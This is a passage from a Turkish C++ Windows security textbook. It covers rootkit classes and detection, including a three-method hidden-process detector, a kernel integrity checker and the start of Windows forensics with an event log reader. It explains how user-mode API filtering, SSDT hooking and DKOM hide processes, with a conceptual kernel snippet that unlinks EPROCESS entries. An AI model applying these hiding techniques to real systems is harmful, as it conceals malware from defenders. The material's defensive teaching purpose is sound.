- Her rootkit türünün **tespit yöntemlerini** ve forensic araçlarını
- Rootkit tespiti yapan araçlar yazacaksınız

> [!NOTE] **Modern C++ Disiplini**
> Bu bölümdeki tespit araçları RAII, smart pointer ve modern error handling ile yazılmıştır. Kernel kavramları bilgi düzeyinde aktarılır — driver kodu Bölüm 15'te işlenmiştir.

> [!IMPORTANT] **Etik ve Yasal Uyarı**
> Rootkit yazmak ve kullanmak ciddi yasal sonuçlar doğurur. Bu bölümün amacı: rootkit mekanizmalarını anlayarak **tespit ve savunma** araçları geliştirmektir.

---

## 27.1 — Rootkit Nedir? Sınıflandırma

### 🏘️ Köylü Mantığı

Bir hırsız evine girip güvenlik kamerasının kablosunu kesiyor. Kamera çalışıyor gibi görünüyor ama aslında kör — hırsız görünmez. Rootkit tam budur: güvenlik araçlarının "gözlerini" manipüle ederek kendi varlığını gizler.

### 🔬 Teknik Derinlik

```
Rootkit Sınıflandırması (Çalıştığı Katmana Göre):

Ring 3 (User-mode):
┌─────────────────────────────────────────────┐
│ User-Mode Rootkit                           │
│ - IAT Hooking (API sonuçlarını filtrele)    │
│ - Inline Hooking (NtQuerySystemInformation) │
│ - DLL Injection (hooking DLL'i yükle)       │
│ Güç: Düşük-Orta  │  Tespit: Kolay          │
└─────────────────────────────────────────────┘

Ring 0 (Kernel-mode):
┌─────────────────────────────────────────────┐
│ Kernel-Mode Rootkit                         │
│ - DKOM (EPROCESS linked list manipülasyonu) │
│ - SSDT Hooking (syscall tablo değiştirme)   │
│ - IRP Hooking (driver IO yönlendirme)       │
│ - Minifilter abuse (dosya gizleme)          │
│ Güç: Yüksek  │  Tespit: Zor                │
└─────────────────────────────────────────────┘

Ring -1 (Hypervisor):
┌─────────────────────────────────────────────┐
│ Hypervisor Rootkit (Blue Pill konsepti)      │
│ - OS'u kendi hypervisor'ünün altına al       │
│ - Tüm syscall'ları intercept et              │
│ Güç: Çok Yüksek  │  Tespit: Çok Zor        │
└─────────────────────────────────────────────┘

Ring -2 (Firmware / UEFI):
┌─────────────────────────────────────────────┐
│ Bootkit / UEFI Rootkit                      │
│ - MBR/VBR üzerine yazma (legacy)            │
│ - UEFI firmware implant (LoJax, MosaicReg.) │
│ - OS yüklenmeden ÖNCE çalışır               │
│ Güç: Maksimum  │  Tespit: Extrem Zor        │
└─────────────────────────────────────────────┘
```

---

## 27.2 — User-Mode Rootkit: API Sonuçlarını Filtreleme

### 🔬 Teknik Derinlik

User-mode rootkit, `NtQuerySystemInformation` gibi API'lerin sonucunu değiştirerek process/dosya/ağ bağlantısı gizler:

```
Normal NtQuerySystemInformation(SystemProcessInformation):
  → [System] → [csrss] → [explorer] → [malware.exe] → [notepad] → ...

Hooked NtQuerySystemInformation:
  → [System] → [csrss] → [explorer] → [notepad] → ...
                                       ↑ malware.exe'nin EPROCESS linked list
                                         girişi atlandı → Task Manager'da görünmez!

Nasıl:
  1. NtQuerySystemInformation'ın orijinal çıktısını al
  2. SYSTEM_PROCESS_INFORMATION linked list'ini gez
  3. Gizlenecek process'i bul → önceki girişin NextEntryOffset'ini
     bu girişi atlayacak şekilde güncelle
  4. Filtrelenmiş sonucu çağırana dön
```

### 📌 Mini Örnek: Process Hiding Detector

```cpp
// rootkit_detector.cpp
// Derleme: cl /EHsc /W4 /std:c++17 rootkit_detector.cpp
// İki farklı yöntemle process listesi alır ve karşılaştırır.
// Fark varsa → rootkit şüphesi!

#include <Windows.h>
#include <TlHelp32.h>
#include <iostream>
#include <iomanip>
#include <set>
#include <string>
#include <vector>
#include <algorithm>
#include <winternl.h>

#pragma comment(lib, "ntdll.lib")

// RAII
class WinHandle {
    HANDLE h_;
public:
    explicit WinHandle(HANDLE h = nullptr) : h_(h) {}
    ~WinHandle() { if (h_ && h_ != INVALID_HANDLE_VALUE) CloseHandle(h_); }
    WinHandle(const WinHandle&) = delete;
    WinHandle& operator=(const WinHandle&) = delete;
    HANDLE Get() const { return h_; }
    bool IsValid() const { return h_ && h_ != INVALID_HANDLE_VALUE; }
};

// Yöntem 1: CreateToolhelp32Snapshot (Win32 API — hooklanabilir)
std::set<DWORD> GetProcessList_Toolhelp() {
    std::set<DWORD> pids;
    WinHandle hSnap(CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0));
    if (!hSnap.IsValid()) return pids;
    
    PROCESSENTRY32 pe = {};
    pe.dwSize = sizeof(pe);
    if (Process32First(hSnap.Get(), &pe)) {
        do {
            pids.insert(pe.th32ProcessID);
        } while (Process32Next(hSnap.Get(), &pe));
    }
    return pids;
}

// Yöntem 2: NtQuerySystemInformation (Native API — daha düşük seviye)
using NtQuerySystemInformationFn = NTSTATUS(WINAPI*)(
    SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);

std::set<DWORD> GetProcessList_NtQuery() {
    std::set<DWORD> pids;
    
    auto NtQuerySysInfo = reinterpret_cast<NtQuerySystemInformationFn>(
        GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation"));
    if (!NtQuerySysInfo) return pids;
    
    ULONG bufSize = 1024 * 1024;  // 1MB
    auto buffer = std::make_unique<uint8_t[]>(bufSize);
    
    NTSTATUS status = NtQuerySysInfo(
        SystemProcessInformation, buffer.get(), bufSize, &bufSize);
    if (status != 0) return pids;
    
    auto* entry = reinterpret_cast<SYSTEM_PROCESS_INFORMATION*>(buffer.get());
    while (true) {
        pids.insert(static_cast<DWORD>(reinterpret_cast<uintptr_t>(entry->UniqueProcessId)));
        if (entry->NextEntryOffset == 0) break;
        entry = reinterpret_cast<SYSTEM_PROCESS_INFORMATION*>(
            reinterpret_cast<uint8_t*>(entry) + entry->NextEntryOffset);
    }
    return pids;
}

// Yöntem 3: Brute-force PID tarama (en zor hooklanır)
std::set<DWORD> GetProcessList_BruteForce() {
    std::set<DWORD> pids;
    
    for (DWORD pid = 0; pid < 65536; pid += 4) {
        HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
        if (h) {
            pids.insert(pid);
            CloseHandle(h);
        }
    }
    return pids;
}

// Process adını bul
std::string GetProcessName(DWORD pid) {
    WinHandle hProc(OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid));
    if (!hProc.IsValid()) return "(erisilemedi)";
    
    char name[MAX_PATH] = {};
    DWORD size = MAX_PATH;
    if (QueryFullProcessImageNameA(hProc.Get(), 0, name, &size)) {
        std::string path(name);
        auto pos = path.find_last_of('\\');
        return (pos != std::string::npos) ? path.substr(pos + 1) : path;
    }
    return "(bilinmiyor)";
}

int main() {
    std::cout << "=== Rootkit Process Hiding Detector ===" << std::endl;
    
    // Üç farklı yöntemle process listesi al
    std::cout << "\n  Tarama baslatiliyor..." << std::endl;
    
    auto toolhelp = GetProcessList_Toolhelp();
    auto ntquery  = GetProcessList_NtQuery();
    auto bruteforce = GetProcessList_BruteForce();
    
    std::cout << "  Toolhelp32  : " << toolhelp.size() << " process" << std::endl;
    std::cout << "  NtQuerySysInfo: " << ntquery.size() << " process" << std::endl;
    std::cout << "  Brute-force : " << bruteforce.size() << " process" << std::endl;
    
    // Karşılaştırma: brute-force'ta olup Toolhelp'te olmayan = GİZLENMİŞ
    std::cout << "\n-- Karsilastirma: Brute-force vs Toolhelp --" << std::endl;
    
    std::vector<DWORD> hidden;
    for (DWORD pid : bruteforce) {
        if (toolhelp.find(pid) == toolhelp.end()) {
            hidden.push_back(pid);
        }
    }
    
    if (hidden.empty()) {
        std::cout << "  [+] Gizli process tespit edilmedi ✓" << std::endl;
    } else {
        std::cout << "  [!] " << hidden.size() 
                  << " GIZLI PROCESS TESPIT EDILDI:" << std::endl;
        for (DWORD pid : hidden) {
            std::cout << "    PID=" << std::setw(6) << pid 
                      << " → " << GetProcessName(pid) << std::endl;
        }
        std::cout << "  [ALERT] User-mode rootkit muhtemel!" << std::endl;
    }
    
    // NtQuery vs Toolhelp karşılaştırması
    std::cout << "\n-- Karsilastirma: NtQuery vs Toolhelp --" << std::endl;
    std::vector<DWORD> ntOnly;
    for (DWORD pid : ntquery) {
        if (toolhelp.find(pid) == toolhelp.end()) ntOnly.push_back(pid);
    }
    
    if (ntOnly.empty()) {
        std::cout << "  [+] Fark yok (ayni hook seviyesi veya hook yok) ✓" << std::endl;
    } else {
        std::cout << "  [!] NtQuery'de var ama Toolhelp'te yok:" << std::endl;
        for (DWORD pid : ntOnly) {
            std::cout << "    PID=" << pid << std::endl;
        }
    }
    
    return 0;
}
```

> [!CAUTION] **UB Tehlikesi: SYSTEM_PROCESS_INFORMATION Casting**
> `NtQuerySystemInformation` tarafından döndürülen buffer'daki yapılar sıkıca paketlenmiştir ve `NextEntryOffset` ile gezilir. Yanlış offset hesabı buffer dışı okumaya (UB) yol açar. Her iterasyonda `NextEntryOffset == 0` kontrolü zorunludur.

---

## 27.3 — Kernel-Mode Rootkit: DKOM

### 🔬 Teknik Derinlik

DKOM (Direct Kernel Object Manipulation), kernel belleğindeki veri yapılarını doğrudan değiştirerek bilgi gizler. En klasik teknik: **EPROCESS linked list'inden process çıkarma**.

```
EPROCESS Linked List (ActiveProcessLinks):

Normal:
  EPROCESS[System] ←→ EPROCESS[csrss] ←→ EPROCESS[explorer] ←→ EPROCESS[malware] ←→ ...
       ↑                                                                               ↓
       └───────────────────────────────────────────────────────────────────────────────┘

DKOM Sonrası:
  EPROCESS[System] ←→ EPROCESS[csrss] ←→ EPROCESS[explorer] ←→ EPROCESS[notepad] ←→ ...
                                                                    ↑
  EPROCESS[malware] hâlâ bellekte ve çalışıyor ama              (atlandı!)
  ActiveProcessLinks listesinden çıkarıldı
  → NtQuerySystemInformation onu GÖRMEZı
  → Task Manager, Process Explorer onu GÖRMEZ
  → Ama scheduler hâlâ çalıştırıyor (thread'ler aktif)!

Kernel kodu (kavramsal):
  // malware'in EPROCESS'ini bul
  PEPROCESS malwareProcess = ...;
  
  // ActiveProcessLinks'ten çıkar
  PLIST_ENTRY entry = (PLIST_ENTRY)((ULONG_PTR)malwareProcess + ACTIVE_LINKS_OFFSET);
  entry->Blink->Flink = entry->Flink;  // Öncekinin sonraki'si = bizden sonraki
  entry->Flink->Blink = entry->Blink;  // Sonrakinin önceki'si = bizden önceki
  
  // Process hâlâ çalışıyor ama LİSTEDE YOK!
```

### Tespit Yöntemleri:

```
DKOM Tespiti:

1. Thread Tarama (PsLookupThreadByThreadId):
   → Thread'ler ayrı liste (ETHREAD) — DKOM genellikle sadece
     process listesine dokunur
   → ThreadListHead → process'i bul → listede yoksa = DKOM!

2. Handle Table Tarama:
   → Kernel object manager handle tablosunu tara
   → Handle'ı olan ama listede olmayan process = gizli

3. PFN (Page Frame Number) Database:
   → Fiziksel bellek sayfalarının sahibi (owning process) bilgisi
   → Sahibi olan ama listede olmayan process = gizli

4. Pool Tag Tarama:
   → EPROCESS yapıları 'Proc' pool tag ile ayrılır
   → Pool'daki tüm 'Proc' tag'lerini tara → listede olmayanlar = gizli

5. Volatility / WinDbg:
   → !process 0 0      → linked list'ten
   → !object \ObjectTypes\Process → object manager'dan
   → İki listenin farkı = DKOM!
```

---

## 27.4 — SSDT Hooking (Tarihsel)

### 🔬 Teknik Derinlik

```
SSDT (System Service Descriptor Table):
  Syscall numarası → kernel fonksiyon adresi eşlemesi

Normal:
  SSDT[0x55] → nt!NtCreateFile (gerçek adres)

Hooked:
  SSDT[0x55] → rootkit!FakeNtCreateFile
                    │
                    ├→ Parametreleri kontrol et
                    ├→ Gizlenecek dosya mı? → STATUS_NOT_FOUND dön
                    └→ Değilse → orijinal nt!NtCreateFile'ı çağır

Koruma (Modern Windows — Vista+):
  - PatchGuard (KPP): SSDT, IDT, GDT gibi kritik yapıları
    periyodik olarak kontrol eder → değişiklik tespit = BSOD!
  - HVCI (Hypervisor-Protected Code Integrity):
    Kernel belleğini hypervisor seviyesinde W^X korur
  - DSE (Driver Signature Enforcement):
    İmzasız driver yüklenemez

Bu yüzden modern rootkit'ler SSDT hooking yerine:
  → DKOM (veri yapısı manipülasyonu — kod değil)
  → Minifilter abuse (meşru mekanizma kötüye kullanımı)
  → Callback kaydırma (callback listesini manipüle et)
```

---

## 27.5 — Bootkit ve UEFI Rootkit

### 🔬 Teknik Derinlik

```
Boot Süreci ve Saldırı Noktaları:

UEFI Firmware (Ring -2)
  │ ← UEFI Rootkit: firmware'e implant (LoJax, MosaicRegressor)
  │    → OS yeniden kurulsa bile HAYATTA KALIR
  │    → Secure Boot bunu ENGELLEMELİ
  ▼
UEFI Boot Manager (bootmgfw.efi)
  │ ← EFI Bootkit: boot manager'ı değiştir
  │    → Secure Boot signature kontrolü bypass
  ▼
Windows Boot Loader (winload.efi)
  │ ← Bootloader patch: kernel yüklenmeden önce değiştir
  │    → DSE/PatchGuard devre dışı bırakılabilir
  ▼
NT Kernel (ntoskrnl.exe)
  │ ← Kernel rootkit: DKOM, callback manipulation
  ▼
User-Mode (ntdll.dll → uygulamalar)
    ← User-mode rootkit: API hooking

Savunma Katmanları:
  1. Secure Boot: UEFI firmware ve bootloader imza kontrolü
  2. Measured Boot: TPM ile boot zinciri hash kaydı
  3. Early Launch Anti-Malware (ELAM): AV driver'ı İLK yüklenir
  4. PatchGuard + HVCI: Kernel bütünlüğü
  5. VBS (Virtualization-Based Security): Credential Guard, HVCI
```

---

## 27.6 — Windows Güvenlik Mekanizmaları Özeti

| Mekanizma | Koruma | Ne Engeller |
|-----------|--------|-------------|
| **Secure Boot** | UEFI | İmzasız bootloader/firmware |
| **ELAM** | Kernel | Kötü niyetli driver'ın ilk yüklenmesi |
| **DSE** | Kernel | İmzasız kernel driver |
| **PatchGuard** | Kernel | SSDT/IDT/GDT/kritik yapı değişikliği |
| **HVCI** | Hypervisor | Kernel belleğinde RWX (kod injection) |
| **VBS** | Hypervisor | Credential theft, kernel exploit |
| **CFG** | User+Kernel | Indirect call hijacking |
| **CET** | CPU (HW) | ROP/JOP saldırıları |
| **ASLR** | OS | Bilinen adres bağımlı exploitler |
| **DEP/NX** | OS/CPU | Stack/heap'te kod çalıştırma |

---

## 27.7 — 🏭 Proje: Kernel Integrity Checker

```cpp
// kernel_integrity.cpp
// Derleme: cl /EHsc /W4 /std:c++17 kernel_integrity.cpp Advapi32.lib
// Sistemdeki güvenlik mekanizmalarının durumunu kontrol eder

#include <Windows.h>
#include <iostream>
#include <string>
#include <iomanip>

#pragma comment(lib, "Advapi32.lib")

// Registry'den DWORD oku
DWORD ReadRegDword(HKEY root, const char* subKey, const char* value) {
    HKEY hKey;
    if (RegOpenKeyExA(root, subKey, 0, KEY_READ, &hKey) != ERROR_SUCCESS) return 0xFFFFFFFF;
    DWORD data = 0, size = sizeof(DWORD), type;
    RegQueryValueExA(hKey, value, nullptr, &type, reinterpret_cast<LPBYTE>(&data), &size);
    RegCloseKey(hKey);
    return data;
}

void PrintStatus(const char* name, bool enabled) {
    std::cout << "  " << std::left << std::setw(35) << name
              << (enabled ? "[ETKIN ✓]" : "[DEVRE DISI ✗]") << std::endl;
}

int main() {
    std::cout << "=== Kernel & Boot Integrity Checker ===" << std::endl;
    
    // ── Secure Boot ──
    DWORD secureBoot = 0;
    DWORD sbSize = sizeof(secureBoot);
    // Firmware environment variable (admin gerekebilir)
    GetFirmwareEnvironmentVariableA("SecureBoot", 
        "{8be4df61-93ca-11d2-aa0d-00e098032b8c}", &secureBoot, sbSize);
    PrintStatus("Secure Boot", secureBoot == 1);
    
    // ── DEP ──
    DWORD depPolicy = GetSystemDEPPolicy();
    PrintStatus("DEP (Data Execution Prevention)", depPolicy >= 1);
    
    // ── ASLR (System-wide) ──
    SYSTEM_INFO si;
    GetNativeSystemInfo(&si);
    PrintStatus("64-bit OS (ASLR adresi genis)", 
                si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64);
    
    // ── HVCI (Hypervisor Code Integrity) ──
    DWORD hvci = ReadRegDword(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity",
        "Enabled");
    PrintStatus("HVCI (Hypervisor Code Integrity)", hvci == 1);
    
    // ── VBS (Virtualization-Based Security) ──
    DWORD vbs = ReadRegDword(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", "EnableVirtualizationBasedSecurity");
    PrintStatus("VBS (Virtualization-Based Security)", vbs == 1);
    
    // ── Credential Guard ──
    DWORD credGuard = ReadRegDword(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", "LsaCfgFlags");
    PrintStatus("Credential Guard", credGuard >= 1);
    
    // ── DSE (Driver Signature Enforcement) ──
    // CI.dll iç durumu — dolaylı kontrol
    DWORD codeSigning = ReadRegDword(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\CI", "UMCIAuditMode");
    PrintStatus("Code Integrity (CI)", codeSigning != 1);
    
    // ── Windows Defender ──
    DWORD defenderDisabled = ReadRegDword(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender", "DisableAntiSpyware");
    PrintStatus("Windows Defender", defenderDisabled != 1);
    
    // ── Kernel Driver Listesi ──
    std::cout << "\n-- Yuklü Kernel Driver'lar (ilk 20) --" << std::endl;
    
    LPVOID drivers[256];
    DWORD needed;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &needed)) {
        int count = needed / sizeof(LPVOID);
        int shown = 0;
        for (int i = 0; i < count && shown < 20; i++) {
            char name[256];
            if (GetDeviceDriverBaseNameA(drivers[i], name, sizeof(name))) {
                // Bilinen EDR/AV driver'ları işaretle
                std::string n(name);
                std::cout << "  [" << std::setw(2) << ++shown << "] "
                          << std::left << std::setw(30) << n;
                
                if (n == "WdFilter.sys")       std::cout << " ← Windows Defender";
                else if (n == "csagent.sys")    std::cout << " ← CrowdStrike";
                else if (n == "SentinelMonitor.sys") std::cout << " ← SentinelOne";
                else if (n == "Notifier.sys")  std::cout << " ← Symantec";
                else if (n == "aswSP.sys")     std::cout << " ← Avast";
                else if (n == "klif.sys")      std::cout << " ← Kaspersky";
                std::cout << std::right << std::endl;
            }
        }
    }
    
    // Risk değerlendirmesi
    std::cout << "\n-- Risk Degerlendirmesi --" << std::endl;
    int score = 0;
    if (secureBoot == 1) score++;
    if (depPolicy >= 1) score++;
    if (hvci == 1) score += 2;
    if (vbs == 1) score += 2;
    if (credGuard >= 1) score++;
    if (defenderDisabled != 1) score++;
    
    std::cout << "  Guvenlik skoru: " << score << "/8" << std::endl;
    if (score >= 7)      std::cout << "  [IYI] Sistem iyi korunmus" << std::endl;
    else if (score >= 4) std::cout << "  [ORTA] Bazi korumalar eksik" << std::endl;
    else                 std::cout << "  [KOTU] Ciddi guvenlik aciklari!" << std::endl;
    
    return 0;
}
```

---

## 27.8 — Bölüm Özeti

| Kavram | Katman | Güç | Tespit |
|--------|--------|-----|--------|
| IAT/Inline Hook | User-mode | Düşük | ntdll integrity check |
| API filtering | User-mode | Orta | Çoklu yöntem karşılaştırma |
| DKOM | Kernel | Yüksek | Thread/pool/handle tarama |
| SSDT Hooking | Kernel (tarihsel) | Yüksek | PatchGuard engeller |
| Minifilter abuse | Kernel | Yüksek | Minifilter stack analizi |
| Bootkit | Firmware | Maksimum | Secure Boot + Measured Boot |
| UEFI Rootkit | Firmware | Maksimum | Firmware hash kontrolü |

| Proje | Teknik | Perspektif |
|-------|--------|-----------|
| `rootkit_detector.cpp` | 3 yöntemli process karşılaştırma (Toolhelp, NtQuery, brute-force) | Savunma |
| `kernel_integrity.cpp` | Güvenlik mekanizması durum kontrolü + driver listesi | Savunma |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Hidden File Detector" (Orta)
İki farklı yöntemle dosya listesi alıp karşılaştıran araç:
- Yöntem 1: `FindFirstFile` / `FindNextFile`
- Yöntem 2: `NtQueryDirectoryFile` (ntdll, doğrudan)
- Fark varsa → rootkit dosya gizliyor olabilir
- Bonus: NTFS MFT doğrudan parse ederek 3. yöntem ekle

### Ödev 2: "Driver Integrity Scanner" (İleri)
Yüklü tüm kernel driver'ları tarayarak:
- Diskteki .sys dosyasının hash'i ile bilinen iyi hash DB karşılaştır
- Dijital imza doğrula (WinVerifyTrust)
- İmzasız veya bilinmeyen driver → `[ALERT]`
- Bilinen rootkit driver isimleriyle eşleştirme

### Ödev 3: "Boot Integrity Verifier" (İleri)
Sistemin boot zincirini doğrulayan araç:
- bootmgfw.efi hash kontrolü
- winload.efi hash kontrolü
- Boot configuration (BCD) dump ve analizi
- Secure Boot durumu + TPM PCR değerleri (varsa)

---

*Sonraki Bölüm: **Bölüm 28 — Windows Forensics: Olay Günlükleri, Prefetch, Shimcache, Amcache ve Artifact Analizi***


# BÖLÜM 28: Windows Forensics — Olay Günlükleri, Prefetch, Shimcache, Amcache ve Artifact Analizi

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bir saldırgan her zaman iz bırakır. Soru şu: bu izleri nerede aramayı bilecek misin?"*

---

## 28.0 — Bu Bölümde Ne Öğreneceksin?

> **Ön Koşullar:** Bölüm 8 (Windows API, Registry), 10 (PE Format), 16 (NTFS/Registry Internals)

- Windows'un otomatik oluşturduğu **forensic artifact'lerin** neler olduğunu
- **Event Log** okuma ve analiz (Security, System, Sysmon)
- **Prefetch** dosyalarını parse ederek program çalıştırma geçmişi çıkarma
- **Shimcache** (AppCompatCache) ve **Amcache** ile binary execution kanıtı toplama
- **NTFS artifact'leri**: $MFT, $UsnJrnl, $LogFile
- **Registry forensic**: UserAssist, ShellBags, MRU listeleri
- Tüm artifact'leri toplayan bir **triage aracı** yazacaksınız

> [!NOTE] **Modern C++ Disiplini**
> Tüm dosya/registry handle'ları RAII ile yönetilir. Binary parse işlemlerinde `std::span` veya açık boyut kontrolü yapılır. Buffer overflow riski taşıyan C API'leri güvenli wrapper ile sarılmıştır.

---

## 28.1 — Forensic Artifact Haritası

### 🏘️ Köylü Mantığı

Bir hırsız evden çıktıktan sonra parmak izi, ayak izi, kamera kaydı, kapının açılma saati kaydı bırakır. Windows da aynı şekilde her program çalışmasını, dosya erişimini, giriş denemesini kaydeder — bile bile değil, OS'un doğal çalışması sonucu. Forensic = bu izleri toplamak.

### 🔬 Artifact Envanteri

```
Windows Forensic Artifact'leri:

Program Çalıştırma Kanıtları:
├── Prefetch        → C:\Windows\Prefetch\*.pf
│   (Son 1024 çalıştırılan program, zaman + dosya erişim listesi)
├── Amcache         → C:\Windows\appcompat\Programs\Amcache.hve
│   (SHA-1 hash, dosya boyutu, ilk çalıştırma zamanı)
├── Shimcache       → Registry: AppCompatCache
│   (Dosya yolu, son değiştirme zamanı, çalıştırılma bayrakları)
├── UserAssist      → NTUSER.DAT: UserAssist (ROT13 encoded)
│   (GUI ile çalıştırılan programlar, çalıştırma sayısı)
└── BAM/DAM         → SYSTEM hive: BackgroundActivityModerator
    (Win10 1709+: son çalıştırma zamanları)

Dosya/Klasör Erişim:
├── $MFT            → NTFS Master File Table (tüm dosya metadata'sı)
├── $UsnJrnl        → NTFS Change Journal (dosya değişiklik logu)
├── ShellBags       → Registry: BagMRU, Bags (klasör görüntüleme geçmişi)
├── LNK files       → Recent Items, Desktop shortcuts
├── Jump Lists      → Taskbar pinned uygulama geçmişi
└── Recycle Bin     → $I / $R dosyaları (silinmiş dosya metadata'sı)

Ağ Etkinliği:
├── SRUM            → System Resource Usage Monitor (ağ kullanım istatistikleri)
├── DNS Cache       → ipconfig /displaydns (anlık)
└── WLAN Events     → Event Log: Microsoft-Windows-WLAN-AutoConfig

Oturum/Kimlik:
├── Security.evtx   → Giriş/çıkış (4624, 4625, 4672)
├── SAM Hive        → Kullanıcı hesapları
└── NTDS.dit        → Active Directory veritabanı (DC'de)
```

---

## 28.2 — Windows Event Log Okuma

### 🔬 Teknik Derinlik

```
Kritik Event ID'ler:

Güvenlik (Security.evtx):
  4624  — Başarılı oturum açma (Logon Type: 2=Interactive, 3=Network, 10=RDP)
  4625  — Başarısız oturum açma (brute-force tespiti)
  4672  — Özel yetki atanması (admin girişi)
  4688  — Yeni process oluşturuldu (command line dahil, audit gerekli)
  4689  — Process sonlandı
  4720  — Kullanıcı hesabı oluşturuldu
  4732  — Kullanıcı local admin grubuna eklendi

Sistem (System.evtx):
  7045  — Yeni servis kuruldu (persistence tespiti!)
  7036  — Servis durumu değişti
  1074  — Sistem kapatma/restart

Sysmon (Microsoft-Windows-Sysmon/Operational):
  1   — Process Create (hash, parent, command line)
  3   — Network Connection
  7   — Image Loaded (DLL)
  8   — CreateRemoteThread (injection tespiti!)
  10  — ProcessAccess (LSASS erişimi → credential dump)
  11  — File Created
  13  — Registry Value Set
  22  — DNS Query
```

### 📌 Mini Örnek: Event Log Reader

```cpp
// event_log_reader.cpp
// Derleme: cl /EHsc /W4 /std:c++17 event_log_reader.cpp Wevtapi.lib
// Çalıştırma: Yönetici olarak (Security log okumak için)

#include <Windows.h>
#include <winevt.h>
#include <iostream>
#include <iomanip>
#include <string>
#include <vector>

#pragma comment(lib, "Wevtapi.lib")

// RAII wrapper for EVT_HANDLE
class EvtHandle {
    EVT_HANDLE h_;
public:
    explicit EvtHandle(EVT_HANDLE h = nullptr) : h_(h) {}
    ~EvtHandle() { if (h_) EvtClose(h_); }
    EvtHandle(const EvtHandle&) = delete;
    EvtHandle& operator=(const EvtHandle&) = delete;
    EVT_HANDLE Get() const { return h_; }
    bool IsValid() const { return h_ != nullptr; }
};

// Event'ten XML render et
std::wstring RenderEventXml(EVT_HANDLE hEvent) {
    DWORD bufSize = 0, propCount = 0;
    EvtRender(nullptr, hEvent, EvtRenderEventXml, 0, nullptr, &bufSize, &propCount);
    
    std::vector<wchar_t> buffer(bufSize / sizeof(wchar_t));
    if (EvtRender(nullptr, hEvent, EvtRenderEventXml,
                   bufSize, buffer.data(), &bufSize, &propCount)) {
        return std::wstring(buffer.data());
    }
    return L"(render basarisiz)";
}

// Basit XML'den değer çıkar (tam XML parser yerine string search)
std::wstring ExtractXmlValue(const std::wstring& xml, const std::wstring& tag) {
    auto openTag = L"<" + tag + L">";
    auto closeTag = L"</" + tag + L">";
    
    auto start = xml.find(openTag);
    if (start == std::wstring::npos) return L"";
    start += openTag.length();
    
    auto end = xml.find(closeTag, start);
    if (end == std::wstring::npos) return L"";
    
    return xml.substr(start, end - start);
}

void QuerySecurityEvents(int maxEvents = 20) {
    std::cout << "\n-- Son " << maxEvents << " Guvenlik Olaylari --" << std::endl;
    
    // XPath sorgusu: son oturum açma olayları (4624, 4625)
    const wchar_t* query = 
        L"*[System[(EventID=4624 or EventID=4625 or EventID=4672 or EventID=4688)]]";
    
    EvtHandle hQuery(EvtQuery(nullptr, L"Security", query,
                               EvtQueryChannelPath | EvtQueryReverseDirection));
    if (!hQuery.IsValid()) {
        std::cerr << "  Security log acilamadi (Yonetici olarak calistirin)" << std::endl;
        return;
    }
    
    EVT_HANDLE events[10];
    DWORD returned;
    int total = 0;
    
    while (total < maxEvents) {
        DWORD toFetch = static_cast<DWORD>(std::min(10, maxEvents - total));
        if (!EvtNext(hQuery.Get(), toFetch, events, 1000, 0, &returned))
            break;
        
        for (DWORD i = 0; i < returned; i++) {
            EvtHandle evt(events[i]);
            auto xml = RenderEventXml(evt.Get());
            
            auto eventId = ExtractXmlValue(xml, L"EventID");
            auto timeCreated = ExtractXmlValue(xml, L"TimeCreated");
            auto computer = ExtractXmlValue(xml, L"Computer");
            
            std::wcout << L"  [" << std::setw(4) << eventId << L"] ";
            
            // Event ID'ye göre açıklama
            if (eventId == L"4624") std::wcout << L"LOGON     ";
            else if (eventId == L"4625") std::wcout << L"FAIL_LOGON";
            else if (eventId == L"4672") std::wcout << L"ADMIN_PRIV";
            else if (eventId == L"4688") std::wcout << L"NEW_PROC  ";
            else std::wcout << L"          ";
            
            // Zaman (kısaltılmış)
            if (timeCreated.length() > 30) {
                auto sysTime = timeCreated.substr(timeCreated.find(L"'") + 1, 19);
                std::wcout << L" " << sysTime;
            }
            std::wcout << std::endl;
            total++;
        }
    }
    
    if (total == 0) std::cout << "  Olay bulunamadi." << std::endl;
    else std::cout << "  Toplam: " << total << " olay listelendi" << std::endl;
}

// Sysmon event'leri oku
void QuerySysmonEvents(int maxEvents = 10) {
    std::cout << "\n-- Son " << maxEvents << " Sysmon Olaylari --" << std::endl;
    
    EvtHandle hQuery(EvtQuery(nullptr, 
        L"Microsoft-Windows-Sysmon/Operational", L"*", 
        EvtQueryChannelPath | EvtQueryReverseDirection));
    
    if (!hQuery.IsValid()) {
        std::cout << "  Sysmon yuklu degil veya log bos." << std::endl;
        return;
    }
    
    EVT_HANDLE events[5];
    DWORD returned;
    int total = 0;
    
    while (total < maxEvents) {
        DWORD toFetch = static_cast<DWORD>(std::min(5, maxEvents - total));
        if (!EvtNext(hQuery.Get(), toFetch, events, 1000, 0, &returned))
            break;
        
        for (DWORD i = 0; i < returned; i++) {
            EvtHandle evt(events[i]);
            auto xml = RenderEventXml(evt.Get());
            auto eventId = ExtractXmlValue(xml, L"EventID");
            
            std::wcout << L"  [Sysmon:" << eventId << L"] ";
            
            if (eventId == L"1") std::wcout << L"ProcessCreate";
            else if (eventId == L"3") std::wcout << L"NetworkConnect";
            else if (eventId == L"8") std::wcout << L"CreateRemoteThread";
            else if (eventId == L"10") std::wcout << L"ProcessAccess";
            else if (eventId == L"11") std::wcout << L"FileCreate";
            else std::wcout << L"Event" << eventId;
            
            std::wcout << std::endl;
            total++;
        }
    }
    
    if (total == 0) std::cout << "  Sysmon olaylari bulunamadi." << std::endl;
}

int main() {
    std::cout << "=== Windows Event Log Reader ===" << std::endl;
    
    QuerySecurityEvents(15);
    QuerySysmonEvents(10);
    
